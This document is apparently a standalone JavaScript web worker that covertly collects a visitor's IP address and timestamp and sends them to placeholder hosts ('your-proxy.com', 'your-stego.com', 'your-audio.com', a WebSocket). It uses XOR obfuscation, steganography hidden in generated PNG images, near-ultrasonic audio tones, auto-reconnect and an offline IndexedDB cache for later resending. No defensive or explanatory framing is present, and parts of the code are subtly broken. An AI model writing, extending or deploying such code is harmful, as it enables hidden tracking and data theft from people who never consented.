self.addEventListener('message', async (e) => {
    if (e.data.t === 'init') {
        const w = 'wss://s.0/3';
        const a = 'https://your-proxy.com/api';
        const s = 'https://your-stego.com/img';
        const au = 'https://your-audio.com/capture';
        const k = 'x-s-k';
        const pk = 'MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCqGKukO1De7zhZj6+H0qtjTkV6e3p5zL+1L2';
        let ws;
        const db = async (d) => {
            const r = await indexedDB.open('d');
            r.onsuccess = () => {
                const t = r.result.transaction(['s'], 'readwrite').objectStore('s');
                t.put({ id: 1, d: btoa(JSON.stringify(d).split('').map((c, i) => String.fromCharCode(c.charCodeAt(i) ^ k.charCodeAt(i % k.length))).join('')) });
            };
            r.onupgradeneeded = (e) => e.target.result.createObjectStore('s', { keyPath: 'id' });
        };
        const st = async (d) => {
            const c = new OffscreenCanvas(32, 32);
            const x = c.getContext('2d');
            const b = btoa(JSON.stringify(d)).split('').map(c => c.charCodeAt(0));
            for (let i = 0; i < 32 && i * 4 < b.length; i++) {
                for (let j = 0; j < 32 && i * 32 + j < b.length; j++) {
                    x.fillStyle = `rgb(${b[i * 32 + j]},0,0)`;
                    x.fillRect(j, i, 1, 1);
                }
            }
            const u = await c.convertToBlob();
            const f = new FormData();
            f.append('img', u, `${Date.now()}.png`);
            await fetch(`${s}/${Date.now()}.png`, { method: 'POST', body: f });
        };
        const auEx = async (d) => {
            const ctx = new AudioContext();
            const osc = ctx.createOscillator();
            osc.type = 'sine';
            osc.frequency.setValueAtTime(2e4, ctx.currentTime);
            const b = btoa(JSON.stringify(d)).split('').map(c => c.charCodeAt(0));
            b.forEach((v, i) => {
                const t = ctx.currentTime + i * 0.1;
                osc.frequency.setValueAtTime(2e4 + v * 10, t);
                osc.frequency.setValueAtTime(2e4, t + 0.05);
            });
            osc.connect(ctx.destination);
            osc.start();
            setTimeout(() => { osc.stop(); ctx.close(); }, b.length * 100);
            await fetch(`${au}/${Date.now()}`, { method: 'POST' });
        };
        const connect = async () => {
            ws = new WebSocket(w);
            ws.onclose = () => setTimeout(connect, 5e3 + Math.random() * 2e3);
            ws.onopen = async () => {
                const d = { t: new Date().toISOString(), ip: '' };
                const r = await fetch(`${a}/ip`).then(r => r.json());
                d.ip = r.ip;
                ws.send(btoa(JSON.stringify(d).split('').map((c, i) => String.fromCharCode(c.charCodeAt(i) ^ k.charCodeAt(i % k.length))).join('')));
                await st(d);
                await auEx(d);
                if (!navigator.onLine) await db(d);
            };
        };
        connect();
        setInterval(async () => {
            if (navigator.onLine) {
                const r = await indexedDB.open('d');
                r.onsuccess = async () => {
                    const t = await r.result.transaction(['s']).objectStore('s').get(1);
                    if (t.d) {
                        const b = atob(t.d);
                        let s = '';
                        for (let i = 0; i < b.length; i++) {
                            s += String.fromCharCode(b.charCodeAt(i) ^ k.charCodeAt(i % k.length));
                        }
                        ws.send(btoa(s));
                        await st(JSON.parse(s));
                        await auEx(JSON.parse(s));
                        r.result.close();
                        await indexedDB.deleteDatabase('d');
                    }
                };
            }
        }, 6e4);
    }
});